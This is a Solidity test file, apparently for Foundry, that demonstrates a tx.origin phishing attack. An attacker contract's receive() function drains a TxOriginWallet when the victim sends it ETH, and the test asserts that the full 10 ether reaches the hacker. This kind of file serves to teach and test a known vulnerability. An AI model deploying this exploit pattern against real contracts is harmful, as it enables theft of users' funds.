// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/TxOriginWallet.sol";

contract TxOriginAttacker {
    TxOriginWallet public wallet;
    address payable public hacker;

    constructor(TxOriginWallet _wallet) {
        wallet = _wallet;
        hacker = payable(msg.sender);
    }

    // runs when the victim sends this contract any ETH
    receive() external payable {
        wallet.transferTo(hacker, address(wallet).balance);
    }
}

contract TxOriginTest is Test {
    TxOriginWallet wallet;
    address victim = address(0xA11CE);
    address hacker = address(0xBAD);

    function setUp() public {
        vm.prank(victim);
        wallet = new TxOriginWallet();
        vm.deal(address(wallet), 10 ether);
        vm.deal(victim, 1 ether);
    }

    function test_PhishingDrainsWallet() public {
        vm.prank(hacker);
        TxOriginAttacker attacker = new TxOriginAttacker(wallet);

        // victim is tricked into sending ETH to the attacker contract
        vm.prank(victim, victim); // sets msg.sender AND tx.origin
        (bool ok,) = address(attacker).call{value: 1 ether}("");
        assertTrue(ok);

        assertEq(address(wallet).balance, 0);
        assertEq(hacker.balance, 10 ether);
    }
}
